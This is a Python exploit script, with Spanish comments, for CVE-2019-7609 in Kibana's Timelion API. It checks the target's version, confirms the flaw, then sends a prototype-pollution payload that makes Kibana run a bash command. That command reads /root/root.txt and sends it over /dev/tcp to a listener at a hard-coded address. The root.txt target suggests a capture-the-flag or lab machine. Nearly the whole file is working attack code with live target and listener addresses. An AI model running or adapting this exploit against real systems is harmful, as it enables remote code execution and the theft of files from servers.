#!/usr/bin/env python
# coding:utf-8
# CVE-2019-7609 Kibana 6.4.2 - leer /root/root.txt -> listener TCP
import re, sys, time, traceback, json, requests
from distutils.version import StrictVersion

TARGET = 'http://10.80.173.184:5601'
LHOST = '192.168.130.56'
LPORT = '8080'

version = None

def get_kibana_version(url):
    global version
    headers = {
        'Referer': url,
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:62.0) Gecko/20100101 Firefox/62.0',
    }
    url = "{}{}".format(url.rstrip("/"), "/app/kibana")
    r = requests.get(url, verify=False, headers=headers, timeout=30)
    patterns = ['&quot;version&quot;:&quot;(.*?)&quot;,', '"version":"(.*?)",']
    for pattern in patterns:
        match = re.findall(pattern, r.text)
        if match:
            version = match[0]
            return match[0]
    return '9.9.9'

def version_compare(standard_version, compare_version):
    try:
        sc1 = StrictVersion(standard_version[0])
        sc2 = StrictVersion(standard_version[1])
        cc = StrictVersion(compare_version)
    except ValueError:
        return False
    if sc1 > cc or (StrictVersion("6.0.0") <= cc and sc2 > cc):
        return True
    return False

def verify(url):
    if not version or not version_compare(["5.6.15", "6.6.1"], version):
        return False
    headers = {
        'Content-Type': 'application/json;charset=utf-8',
        'Referer': url,
        'kbn-version': version,
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:62.0) Gecko/20100101 Firefox/62.0',
    }
    data = '{"sheet":[".es(*)"],"time":{"from":"now-1m","to":"now","mode":"quick","interval":"auto","timezone":"Asia/Shanghai"}}'
    url = "{}{}".format(url.rstrip("/"), "/api/timelion/run")
    r = requests.post(url, data=data, verify=False, headers=headers, timeout=20)
    if r.status_code == 200 and 'application/json' in r.headers.get('content-type', '') and '"seriesList"' in r.text:
        return True
    return False

def read_root(target, ip, port):
    global version
    # Comando bash: leer /root/root.txt y enviarlo al listener TCP
    bash_cmd = "cat /root/root.txt > /dev/tcp/%s/%s" % (ip, port)
    
    # Construir la expresión Timelion (código JS que se ejecutará en Kibana)
    # En JS: require("child_process").exec("bash -c 'COMANDO'")
    # Las comillas simples dentro del string JS delimitado por comillas dobles se escapan con \
    js_cmd = "bash -c '" + bash_cmd + "'"
    js_exec = 'require("child_process").exec("' + js_cmd.replace("'", "\\'") + '")'
    
    # Payload Timelion completo (prototype pollution)
    timelion = ('.es(*).props(label.__proto__.env.AAAA=\''
                + js_exec
                + ');process.exit()//\').props(label.__proto__.env.NODE_OPTIONS=\'--require /proc/self/environ\')')
    
    # Construir JSON válido con json.dumps
    body = {"sheet": [timelion],
            "time": {"from": "now-15m", "to": "now", "mode": "quick", "interval": "10s", "timezone": "Asia/Shanghai"}}
    data = json.dumps(body)
    
    print('[*] Comando bash:', bash_cmd)
    print('[*] JS exec:', js_exec)
    print('[*] Timelion:', timelion[:200], '...')
    print('[*] JSON:', data[:200], '...')
    
    headers = {
        'Content-Type': 'application/json;charset=utf-8',
        'kbn-version': version,
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:62.0) Gecko/20100101 Firefox/62.0',
    }
    url = "{}{}".format(target.rstrip("/"), "/api/timelion/run")
    r1 = requests.post(url, data=data, verify=False, headers=headers, timeout=20)
    print('[*] Exploit enviado. HTTP', r1.status_code, '|', r1.text[:300])
    if r1.status_code == 200:
        trigger_url = "{}{}".format(target.rstrip("/"), "/socket.io/?EIO=3&transport=polling&t=MtjhZoM")
        new_headers = headers
        new_headers.update({'kbn-xsrf': 'professionally-crafted-string-of-text'})
        r2 = requests.get(trigger_url, verify=False, headers=new_headers, timeout=20)
        print('[*] Trigger socket.io HTTP', r2.status_code, '|', r2.text[:200])
        time.sleep(5)
        return True
    return False

if __name__ == "__main__":
    target = TARGET.rstrip('/')
    if "://" not in target:
        target = "http://" + target
    try:
        v = get_kibana_version(target)
        print('[*] Kibana version:', v)
        result = verify(target)
        if result:
            print('[+] CVE-2019-7609 confirmada')
            ok = read_root(target, LHOST, LPORT)
            if ok:
                print('[+] Comando enviado. Revisa el listener en', LHOST, ':', LPORT)
            else:
                print('[-] No se pudo ejecutar el comando')
        else:
            print('[-] Vulnerabilidad no confirmada')
    except Exception as e:
        print('[-] Error:', e)
        traceback.print_exc()
